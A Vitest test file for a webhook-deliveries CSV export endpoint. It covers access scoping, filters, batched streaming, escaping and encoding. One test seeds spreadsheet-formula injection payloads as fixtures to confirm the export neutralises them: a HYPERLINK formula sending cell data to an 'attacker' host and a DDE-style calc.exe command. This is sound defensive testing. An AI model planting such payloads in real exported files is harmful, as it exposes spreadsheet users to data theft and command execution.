import { describe, it, expect, beforeEach, vi } from "vitest";

// SQL flattener mirrors the helper in webhook-redeliver.test.ts so
// we can pattern-match drizzle's emitted SQL without a real Postgres.
function flatten(q: any, text: string[], params: any[]): void {
  if (q === null || q === undefined) { text.push("?"); params.push(q); return; }
  if (typeof q === "string" || typeof q === "number" || typeof q === "boolean") {
    text.push("?"); params.push(q); return;
  }
  if (Array.isArray(q)) { for (const c of q) flatten(c, text, params); return; }
  if (q.value !== undefined && !Array.isArray(q.queryChunks)) {
    if (Array.isArray(q.value)) text.push(q.value.join(""));
    else text.push(String(q.value));
    return;
  }
  if (Array.isArray(q.queryChunks)) {
    for (const c of q.queryChunks) flatten(c, text, params);
    return;
  }
  text.push("?"); params.push(q);
}
function compile(q: any): { text: string; params: any[] } {
  const t: string[] = []; const p: any[] = [];
  flatten(q, t, p);
  return { text: t.join("").toLowerCase().replace(/\s+/g, " ").trim(), params: p };
}

type Sub = {
  id: number; org_id: number; branch_id: number | null;
  url: string; secret: string; event_types: string[]; active: boolean;
};
type Delivery = {
  id: number; subscription_id: number;
  event_id: string; event_type: string;
  status: string; attempts: number;
  response_code: number | null; last_error: string | null;
  next_attempt_at: string; delivered_at: string | null;
  created_at: string;
  // Task #833: BIGINT in Postgres → string from pg in production.
  // null on legacy rows that pre-date the byte-counter backfill.
  request_body_bytes: number | string | null;
  // Task #238: array of header names HIMS discarded for this delivery.
  // The CSV projects COALESCE(array_length(...), 0) so the export
  // always carries a count (0 when nothing was dropped).
  dropped_response_headers: string[] | null;
};

const subs: Sub[] = [];
const deliveries: Delivery[] = [];

vi.mock("@workspace/db", () => ({
  db: {
    execute: vi.fn(async (q: any) => {
      const { text, params } = compile(q);
      if (
        text.includes("create table") || text.includes("alter table") ||
        text.includes("create index") || text.includes("create unique index")
      ) return { rows: [] };

      // ─── getSubscription (preflight RBAC) ───────────────────────────────
      if (text.includes("from webhook_subscriptions") && text.includes("select id, branch_id, url")) {
        const id = Number(params[0]);
        const orgId = Number(params[1]);
        const hasBranchFilter = text.includes("branch_id = any");
        const branchIds: number[] | null = hasBranchFilter
          ? String(params[2]).replace(/[{}]/g, "").split(",").map(Number)
          : null;
        const row = subs.find(s =>
          s.id === id && s.org_id === orgId &&
          (branchIds === null || (s.branch_id !== null && branchIds.includes(s.branch_id))),
        );
        return { rows: row ? [{ ...row }] : [] };
      }

      // streamDeliveriesForSubscription per-batch SELECT — same SELECT
      // prefix as listDeliveriesForSubscription but without payload.
      if (
        text.startsWith("select id, subscription_id, event_id, event_type, status, attempts, response_code, last_error, next_attempt_at") &&
        text.includes("from webhook_deliveries") &&
        !text.includes("d.payload") && !text.includes(", payload,")
      ) {
        let i = 0;
        const subId = Number(params[i++]);
        const orgId = Number(params[i++]);
        const valid = subs.some(s => s.id === subId && s.org_id === orgId);
        if (!valid) return { rows: [] };
        let statusFilter: string | null = null;
        let eventLike: string | null = null;
        let since: Date | null = null;
        let until: Date | null = null;
        let cursor: number | null = null;
        if (text.includes("and status =")) statusFilter = String(params[i++]);
        if (text.includes("and event_type ilike")) {
          eventLike = String(params[i++]).toLowerCase().replace(/%/g, "");
        }
        if (text.includes("and created_at >=")) since = new Date(String(params[i++]));
        if (text.includes("and created_at <=")) until = new Date(String(params[i++]));
        if (text.includes("and id <")) cursor = Number(params[i++]);
        const limitVal = Number(params[i]);
        const filtered = deliveries
          .filter(d => d.subscription_id === subId)
          .filter(d => statusFilter === null || d.status === statusFilter)
          .filter(d => eventLike === null || d.event_type.toLowerCase().includes(eventLike))
          .filter(d => since === null || new Date(d.created_at) >= since)
          .filter(d => until === null || new Date(d.created_at) <= until)
          .filter(d => cursor === null || d.id < cursor)
          .sort((a, b) => b.id - a.id)
          .slice(0, Number.isFinite(limitVal) && limitVal > 0 ? limitVal : undefined);
        // Mirror the SQL projection COALESCE(array_length(...), 0) so
        // the service's coercion path sees the same shape pg returns.
        const projected = filtered.map(d => ({
          ...d,
          dropped_response_headers_count: d.dropped_response_headers
            ? d.dropped_response_headers.length
            : 0,
        }));
        return { rows: projected };
      }

      return { rows: [] };
    }),
  },
  pool: { query: vi.fn(), end: vi.fn() },
}));

vi.mock("../services/abdm/gateway", () => ({
  validateEgressUrl: () => ({ ok: true }),
}));

const requestUser: { userId: number; role: string; branchId: number | null; orgId: number; allowedBranchIds?: number[] } = {
  userId: 7, role: "super_admin", branchId: null, orgId: 10,
};
vi.mock("../middleware/auth", () => ({
  requireAuth: (req: any, _res: any, next: any) => {
    req.user = { ...requestUser, id: requestUser.userId, username: "tester", sessionId: 1 };
    if (requestUser.allowedBranchIds !== undefined) {
      req.allowedBranchIds = requestUser.allowedBranchIds;
    }
    next();
  },
  requireRole: () => (_req: any, _res: any, next: any) => next(),
}));
vi.mock("../middleware/api-key", () => ({
  requireApiKey: (_req: any, _res: any, next: any) => next(),
  requireScope: () => (_req: any, _res: any, next: any) => next(),
}));

import express from "express";
import request from "supertest";
import publicApiRouter from "../routes/public-api";

function makeApp() {
  const app = express();
  app.use(express.json());
  app.use("/api", publicApiRouter);
  return app;
}

let nextSubId = 1;
let nextDelivId = 1;

function seedSub(orgId: number, branchId: number | null, active = true): Sub {
  const s: Sub = {
    id: nextSubId++, org_id: orgId, branch_id: branchId,
    url: "https://e.example.com", secret: "whsec_x",
    event_types: ["patient.created"], active,
  };
  subs.push(s);
  return s;
}
function seedDelivery(
  subId: number,
  overrides: Partial<Delivery> = {},
): Delivery {
  const id = nextDelivId++;
  const d: Delivery = {
    id, subscription_id: subId,
    event_id: `evt_${id}`, event_type: "patient.created",
    status: "delivered", attempts: 1, response_code: 200, last_error: null,
    next_attempt_at: "2026-01-01T00:00:00.000Z",
    delivered_at: "2026-01-01T00:00:01.000Z",
    created_at: "2026-01-01T00:00:00.000Z",
    request_body_bytes: null,
    dropped_response_headers: null,
    ...overrides,
  };
  deliveries.push(d);
  return d;
}

beforeEach(() => {
  subs.length = 0; deliveries.length = 0;
  nextSubId = 1; nextDelivId = 1;
  requestUser.userId = 7;
  requestUser.role = "super_admin";
  requestUser.branchId = null;
  requestUser.orgId = 10;
  delete requestUser.allowedBranchIds;
});

// Pull the raw streamed bytes — supertest's text decoder strips the BOM.
async function getCsv(path: string): Promise<{ status: number; headers: Record<string, string>; body: Buffer }> {
  const r = await request(makeApp())
    .get(path)
    .buffer(true)
    .parse((response, cb) => {
      const chunks: Buffer[] = [];
      response.on("data", (c: Buffer) => chunks.push(c));
      response.on("end", () => cb(null, Buffer.concat(chunks)));
    });
  return { status: r.status, headers: r.headers as Record<string, string>, body: r.body as Buffer };
}

describe("GET /public-api/webhooks/:id/deliveries.csv", () => {
  it("returns the filtered feed as a streamed CSV with BOM and the documented columns", async () => {
    const s = seedSub(10, null);
    seedDelivery(s.id, { event_type: "patient.created", status: "delivered", response_code: 200 });
    seedDelivery(s.id, { event_type: "appointment.created", status: "failed", response_code: 500, last_error: "boom" });

    const r = await getCsv(`/api/public-api/webhooks/${s.id}/deliveries.csv`);
    expect(r.status).toBe(200);
    expect(r.headers["content-type"]).toMatch(/text\/csv/);
    expect(r.headers["content-disposition"]).toMatch(/attachment; filename="webhook-1-deliveries-/);
    // UTF-8 BOM so Excel auto-detects encoding.
    expect(r.body[0]).toBe(0xef);
    expect(r.body[1]).toBe(0xbb);
    expect(r.body[2]).toBe(0xbf);
    const text = r.body.toString("utf8").slice(1); // strip BOM for line parsing
    const lines = text.split("\n").filter(l => l.length > 0);
    expect(lines[0]).toBe(
      "id,subscription_id,event_id,event_type,status,attempts,response_code,created_at,next_attempt_at,delivered_at,last_error,request_body_bytes,dropped_response_headers_count",
    );
    // Newest-first ordering — id=2 (appointment.created) before id=1.
    expect(lines[1]?.startsWith("2,")).toBe(true);
    expect(lines[1]).toContain("appointment.created");
    expect(lines[1]).toContain("failed");
    expect(lines[1]).toContain("500");
    expect(lines[1]).toContain("boom");
    expect(lines[2]?.startsWith("1,")).toBe(true);
    expect(lines[2]).toContain("patient.created");
  });

  it("returns 404 for a subscription belonging to another org (no leak)", async () => {
    seedSub(99, null); // foreign org
    const r = await request(makeApp()).get(`/api/public-api/webhooks/1/deliveries.csv`);
    expect(r.status).toBe(404);
    expect(r.body).toEqual({ error: "not_found" });
  });

  it("returns 404 for a subscription outside the branch admin's scope (mirrors JSON list RBAC)", async () => {
    const own = seedSub(10, 1);
    seedDelivery(own.id);
    const otherBranchSub = seedSub(10, 2);
    seedDelivery(otherBranchSub.id);
    requestUser.role = "branch_admin";
    requestUser.branchId = 1;
    requestUser.allowedBranchIds = [1];

    // Own branch's subscription downloads fine.
    const ok = await getCsv(`/api/public-api/webhooks/${own.id}/deliveries.csv`);
    expect(ok.status).toBe(200);

    // Other branch's subscription is invisible (404, not 403, to avoid
    // confirming it exists).
    const blocked = await request(makeApp()).get(
      `/api/public-api/webhooks/${otherBranchSub.id}/deliveries.csv`,
    );
    expect(blocked.status).toBe(404);
  });

  it("respects the status query filter", async () => {
    const s = seedSub(10, null);
    seedDelivery(s.id, { status: "delivered" });
    seedDelivery(s.id, { status: "failed", last_error: "HTTP 500" });
    seedDelivery(s.id, { status: "delivered" });

    const r = await getCsv(`/api/public-api/webhooks/${s.id}/deliveries.csv?status=failed`);
    expect(r.status).toBe(200);
    const lines = r.body.toString("utf8").slice(1).split("\n").filter(l => l.length > 0);
    // Header + exactly one matching delivery.
    expect(lines).toHaveLength(2);
    expect(lines[1]).toContain("failed");
    expect(lines[1]).toContain("HTTP 500");
  });

  it("respects the eventType (substring) and date-range query filters together", async () => {
    const s = seedSub(10, null);
    const a = seedDelivery(s.id, { event_type: "patient.created", created_at: "2026-01-01T00:00:00.000Z" });
    const b = seedDelivery(s.id, { event_type: "appointment.created", created_at: "2026-02-01T00:00:00.000Z" });
    const c = seedDelivery(s.id, { event_type: "appointment.cancelled", created_at: "2026-03-01T00:00:00.000Z" });

    const r = await getCsv(
      `/api/public-api/webhooks/${s.id}/deliveries.csv` +
      `?eventType=appointment&since=2026-01-15T00:00:00.000Z&until=2026-02-15T00:00:00.000Z`,
    );
    expect(r.status).toBe(200);
    const text = r.body.toString("utf8").slice(1);
    expect(text).toContain("appointment.created");
    expect(text).not.toContain("patient.created");
    expect(text).not.toContain("appointment.cancelled");
    // Quiet the unused-vars linter — `a`/`c` are seeded for negative
    // assertions above, the explicit reads document the intent.
    expect(a.id).not.toBe(b.id);
    expect(c.id).not.toBe(b.id);
  });

  it("streamDeliveriesForSubscription paginates across multiple batches when the feed exceeds batchSize", async () => {
    // The HTTP route doesn't expose batchSize, but the underlying
    // service does — exercising it directly is the only way to prove
    // the cursor-driven batch loop actually iterates and stitches
    // batches together correctly (vs. a single SELECT masquerading as
    // streaming). 7 rows / batchSize 3 = 3 SQL round-trips (3+3+1).
    const { streamDeliveriesForSubscription } = await import("../services/public-api/webhooks");
    const s = seedSub(10, null);
    for (let n = 0; n < 7; n++) seedDelivery(s.id);

    const seenBatches: number[][] = [];
    for await (const batch of streamDeliveriesForSubscription(10, s.id, { batchSize: 3 })) {
      seenBatches.push(batch.map(r => r.id));
    }
    // 3 + 3 + 1 — exactly 3 service batches, newest-first.
    expect(seenBatches).toEqual([[7, 6, 5], [4, 3, 2], [1]]);
  });

  it("neutralises spreadsheet-formula injection in string cells (=, +, -, @, tab, CR)", async () => {
    // OWASP CSV-injection: a leading =/+/-/@/\t/\r in any cell can be
    // interpreted as a formula by Excel. last_error in particular is
    // partner-supplied and a likely vector. The route prefixes such
    // cells with a single quote and quotes the cell defensively.
    const s = seedSub(10, null);
    seedDelivery(s.id, { status: "failed", response_code: 500,
      last_error: '=HYPERLINK("http://attacker/?l="&A1,"click")' });
    seedDelivery(s.id, { status: "failed", response_code: 500,
      last_error: '+CMD|"/c calc.exe"!A1' });
    seedDelivery(s.id, { status: "failed", response_code: 500,
      last_error: '@SUM(1+2)' });
    seedDelivery(s.id, { event_type: "-evil.event", status: "failed", response_code: 500,
      last_error: '\tleading-tab' });
    seedDelivery(s.id, { event_type: "\rmalicious", status: "failed", response_code: 500,
      last_error: 'normal' });

    const r = await getCsv(`/api/public-api/webhooks/${s.id}/deliveries.csv`);
    expect(r.status).toBe(200);
    const text = r.body.toString("utf8").slice(1);
    expect(text).toContain('"\'=HYPERLINK(""http://attacker/?l=""&A1,""click"")"');
    expect(text).toContain('"\'+CMD|""/c calc.exe""!A1"');
    expect(text).toContain('"\'@SUM(1+2)"');
    expect(text).toContain('"\'-evil.event"');
    expect(text).toContain('"\'\tleading-tab"');
    expect(text).toContain('"\'\rmalicious"');
    // No raw, un-prefixed dangerous lead anywhere mid-cell line.
    for (const line of text.split("\n").filter(Boolean).slice(1)) {
      const cells = line.split(",");
      for (const c of cells) {
        const inner = c.startsWith('"') ? c.slice(1) : c;
        if (inner && /^[=+\-@\t\r]/.test(inner) && !inner.startsWith("'")) {
          throw new Error(`unescaped formula leader in cell: ${JSON.stringify(c)}`);
        }
      }
    }
  });

  it("RFC-4180 escapes commas / quotes / newlines in the last_error column", async () => {
    const s = seedSub(10, null);
    seedDelivery(s.id, {
      status: "failed",
      response_code: 500,
      last_error: 'partner said: "bad request", line\nbreak',
    });
    const r = await getCsv(`/api/public-api/webhooks/${s.id}/deliveries.csv`);
    expect(r.status).toBe(200);
    const text = r.body.toString("utf8").slice(1);
    // The escaped cell wraps the value in quotes and doubles internal
    // quotes per RFC-4180.
    expect(text).toContain('"partner said: ""bad request"", line\nbreak"');
  });

  // Task #833: payload size in the deliveries CSV export so admins
  // can sort/audit large payloads without opening every drawer.
  it("includes request_body_bytes from webhook_deliveries and emits empty for legacy NULL rows", async () => {
    const s = seedSub(10, null);
    // Mix: numeric BIGINT, string BIGINT (pg returns oversize as
    // string), and legacy NULL — covers the full coercion path.
    seedDelivery(s.id, { request_body_bytes: 4321 });
    seedDelivery(s.id, { request_body_bytes: "987654" });
    seedDelivery(s.id, { request_body_bytes: null });

    const r = await getCsv(`/api/public-api/webhooks/${s.id}/deliveries.csv`);
    expect(r.status).toBe(200);
    const lines = r.body.toString("utf8").slice(1).split("\n").filter(l => l.length > 0);
    // Header carries the new column near the end so existing index-
    // based consumers don't shift. (dropped_response_headers_count is
    // appended after it — see Task #238 — so request_body_bytes is no
    // longer the very last column.)
    const header = lines[0]!.split(",");
    const sizeIdx = header.indexOf("request_body_bytes");
    expect(sizeIdx).toBeGreaterThan(-1);
    // Newest-first: id=3 (NULL), id=2 ("987654"), id=1 (4321).
    expect(lines[1]!.split(",")[sizeIdx]).toBe("");
    expect(lines[2]!.split(",")[sizeIdx]).toBe("987654");
    expect(lines[3]!.split(",")[sizeIdx]).toBe("4321");
  });

  // Task #238: dropped-headers count in the deliveries CSV export so
  // admins triaging rows where HIMS discarded response headers keep
  // that signal offline — matching the JSON list endpoints + UI.
  it("includes dropped_response_headers_count and emits 0 for rows with no dropped headers", async () => {
    const s = seedSub(10, null);
    // Mix: two headers dropped, none dropped (empty array), and the
    // legacy NULL column — all three must project a concrete count.
    seedDelivery(s.id, { dropped_response_headers: ["x-trace-id", "set-cookie"] });
    seedDelivery(s.id, { dropped_response_headers: [] });
    seedDelivery(s.id, { dropped_response_headers: null });

    const r = await getCsv(`/api/public-api/webhooks/${s.id}/deliveries.csv`);
    expect(r.status).toBe(200);
    const lines = r.body.toString("utf8").slice(1).split("\n").filter(l => l.length > 0);
    const header = lines[0]!.split(",");
    // Appended at the very end so existing index-based consumers don't shift.
    expect(header[header.length - 1]).toBe("dropped_response_headers_count");
    const dropIdx = header.indexOf("dropped_response_headers_count");
    expect(dropIdx).toBeGreaterThan(-1);
    // Newest-first: id=3 (NULL → 0), id=2 ([] → 0), id=1 (2 headers → 2).
    expect(lines[1]!.split(",")[dropIdx]).toBe("0");
    expect(lines[2]!.split(",")[dropIdx]).toBe("0");
    expect(lines[3]!.split(",")[dropIdx]).toBe("2");
  });

  it("preserves multibyte UTF-8 (non-Latin error strings) thanks to the BOM + utf-8 charset header", async () => {
    const s = seedSub(10, null);
    const NON_LATIN = "हिन्दी 中文 तமிழ்";
    seedDelivery(s.id, { status: "failed", response_code: 500, last_error: NON_LATIN });
    const r = await getCsv(`/api/public-api/webhooks/${s.id}/deliveries.csv`);
    expect(r.status).toBe(200);
    expect(r.body.toString("utf8")).toContain(NON_LATIN);
  });
});
